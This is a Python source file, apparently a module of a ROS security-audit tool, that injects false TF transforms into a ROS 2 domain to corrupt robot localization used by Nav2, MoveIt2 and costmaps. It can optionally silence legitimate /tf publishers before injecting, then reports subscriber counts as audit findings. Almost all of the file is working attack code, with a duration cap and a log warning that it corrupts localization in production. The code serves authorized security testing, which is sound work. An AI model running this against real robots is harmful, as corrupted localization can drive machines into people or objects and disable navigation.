"""
ros2_tf_poison: Publish false TF transforms in ROS 2, corrupting the tree
of transforms used by Nav2, MoveIt2, and the costmap.
"""
from __future__ import annotations

import json
import math
import os
import time

from rosario_contracts import AttackModule, AuditReportSchema, Finding, Severity, TargetParams, suppress_ros2_publishers


def _build_poison_node_class():
    """Define _TFPoisonNode lazily (depends on rclpy, imported inside run)."""
    import rclpy  # noqa: F401  — ensure availability before subclassing Node
    from rclpy.node import Node
    from geometry_msgs.msg import TransformStamped
    from tf2_ros import TransformBroadcaster

    class _TFPoisonNode(Node):
        def __init__(self, parent_frame: str, child_frame: str, offset_x: float, offset_y: float, yaw_deg: float):
            super().__init__("rosario_tf_poison")
            self.br = TransformBroadcaster(self)
            self.parent_frame = parent_frame
            self.child_frame = child_frame
            self.offset_x = offset_x
            self.offset_y = offset_y
            self.yaw = math.radians(yaw_deg)
            self.count = 0
            self._TransformStamped = TransformStamped

        def publish_poison(self) -> None:
            t = self._TransformStamped()
            t.header.stamp = self.get_clock().now().to_msg()
            t.header.frame_id = self.parent_frame
            t.child_frame_id = self.child_frame

            t.transform.translation.x = self.offset_x
            t.transform.translation.y = self.offset_y
            t.transform.translation.z = 0.0

            half = self.yaw / 2
            t.transform.rotation.x = 0.0
            t.transform.rotation.y = 0.0
            t.transform.rotation.z = math.sin(half)
            t.transform.rotation.w = math.cos(half)

            self.br.sendTransform(t)
            self.count += 1

    return _TFPoisonNode


class ROS2TFPoisonModule(AttackModule):
    MODULE_NAME = "ros2_tf_poison"
    ROS_VERSION = "2"
    PHASE = "exploit"
    DEFAULT_DURATION = 15
    DESCRIPTION = "Publish false TF transforms and observe subscribers; does not verify navigation or SLAM changes."
    REQUIRED_PARAMS = []
    OPTIONAL_PARAMS = [
        "tf_parent_frame", "tf_child_frame", "tf_offset_x", "tf_offset_y", "tf_yaw_deg",
        "duration_seconds", "suppress_legit_publisher",
    ]

    def validate_params(self, params: TargetParams) -> None:
        pass

    def snapshot(self, params: TargetParams) -> dict | None:
        # The effect is transient (publishing stops on completion): there is no state
        # persistent state to save, but declaring it enables the undo button.
        return {}

    def revert(self, snapshot: dict, params: TargetParams) -> str:
        return ("The module has finished and stopped publishing false TF; the legitimate TF tree "
                "is overridden as soon as the real publisher emits. No persistent state.")

    def run(self, params: TargetParams) -> AuditReportSchema:
        import rclpy

        os.environ["ROS_DOMAIN_ID"] = str(int(params.ros_domain_id))

        parent_frame = params.tf_parent_frame or "map"
        child_frame = params.tf_child_frame or "odom"
        duration = min(params.duration_seconds, 60)
        # Interactive 3D editor: use a custom offset if supplied by the client
        # (dragging a frame in the TF tree), otherwise use the historical default.
        offset_x = params.tf_offset_x if params.tf_offset_x is not None else 10.0
        offset_y = params.tf_offset_y if params.tf_offset_y is not None else 10.0
        yaw_deg = params.tf_yaw_deg if params.tf_yaw_deg is not None else 90.0

        self.log.info(f"Starting ROS 2 TF poison: {parent_frame}→{child_frame} for {duration}s")
        self.log.warning("WARNING: this will corrupt robot localization in production")

        suppress_results: dict[str, str] = {}
        if params.suppress_legit_publisher:
            self.log.warning("Silencing legitimate /tf publisher(s) before injection (opt-in, best-effort)")
            env = {**os.environ, "ROS_DOMAIN_ID": str(int(params.ros_domain_id))}
            suppress_results = suppress_ros2_publishers(["/tf"], env)
            for node, outcome in suppress_results.items():
                self.log.info(f"suppress: {node} → {outcome}")

        rclpy.init()
        _TFPoisonNode = _build_poison_node_class()
        node = _TFPoisonNode(parent_frame, child_frame, offset_x, offset_y, yaw_deg)

        start = time.time()
        tf_consumers = 0  # Number of /tf subscribers → consumers of the poisoned TF.
        try:
            while time.time() - start < duration:
                node.publish_poison()
                rclpy.spin_once(node, timeout_sec=0.1)
                time.sleep(0.1)  # 10 Hz

                if node.count % 50 == 1:
                    self.log.warning(f"[TF POISON] Published {node.count} false TF transforms ({parent_frame}→{child_frame})")
            tf_consumers = node.count_subscribers("/tf")
        except Exception as e:
            self.log.warning(f"TF poison error: {e}")
        finally:
            node.destroy_node()
            rclpy.shutdown()

        published = node.count

        # Effect: poisoned TF only has impact if there are /tf consumers (Nav2/MoveIt/SLAM
        # tf2 listeners). Publishing without consumers corrupts nothing observable.
        if published == 0:
            severity = Severity.INFO
            primary = Finding(
                title="TF poison published no messages",
                description="No transforms were published (possible failure to connect to the domain).",
                evidence=f"domain_id={params.ros_domain_id}",
                severity=Severity.INFO,
                confidence="potential",
            )
        elif tf_consumers > 0:
            severity = Severity.HIGH
            suppressed_ok = [n for n, r in suppress_results.items() if r == "ok"]
            suppress_note = (
                f" Legitimate publisher(s) silenced before injection: {', '.join(suppressed_ok)}."
                if suppressed_ok else
                " The legitimate publisher (if any) remains active — it may overwrite the false TF in practice."
                if params.suppress_legit_publisher else ""
            )
            primary = Finding(
                title=f"False TF published with subscriber detected: {parent_frame}→{child_frame} ({published} times)",
                description=f"Published {published} false transforms (offset +{offset_x}m X, +{offset_y}m Y, "
                            f"{yaw_deg}° yaw) and detected {tf_consumers} subscriber(s) connected to /tf. "
                            f"It was not verified that a consumer received them or that its localization changed.{suppress_note}",
                evidence=f"parent={parent_frame}, child={child_frame}, tf_consumers={tf_consumers}",
                severity=Severity.HIGH,
                confidence="likely",
            )
        else:
            severity = Severity.LOW
            primary = Finding(
                title=f"Fake TF published with no consumers: {parent_frame}→{child_frame} ({published} times)",
                description=f"Published {published} false transforms, but no node is subscribed to /tf: "
                            f"no subscribers were observed; this does not prove that a remote node accepts the publication.",
                evidence=f"parent={parent_frame}, child={child_frame}, tf_consumers=0",
                severity=Severity.LOW,
                confidence="potential",
            )

        findings = [primary]
        if published > 0:
            findings.append(Finding(
                title="Local publication on /tf without verified remote policy",
                description="An /tf publisher was created on this worker. The test alone does not establish "
                            "whether remote participants authorize publishing in the domain.",
                evidence=f"domain_id={params.ros_domain_id}",
                severity=Severity.INFO,
                confidence="potential",
            ))

        self.log.success(f"TF poison: {published} transforms, {tf_consumers} /tf consumers")

        return AuditReportSchema(
            session_id=params.audit_session_id,
            module_name=self.MODULE_NAME,
            severity=severity,
            summary=(f"TF poison {parent_frame}→{child_frame}: {published} transforms, "
                     f"{tf_consumers} consumer(s) → "
                     f"{'subscriber detected; effect unverified' if (published and tf_consumers) else 'no subscribers observed' if published else 'nothing published'}."),
            findings=findings,
            raw_output=json.dumps({
                "parent_frame": parent_frame,
                "child_frame": child_frame,
                "duration_seconds": duration,
                "transforms_published": published,
                "tf_consumers": tf_consumers,
                "offset": {"x": offset_x, "y": offset_y, "yaw_deg": yaw_deg},
                "suppress_legit_publisher": params.suppress_legit_publisher,
                "suppress_results": suppress_results,
            }, indent=2),
            success=published > 0,
        )
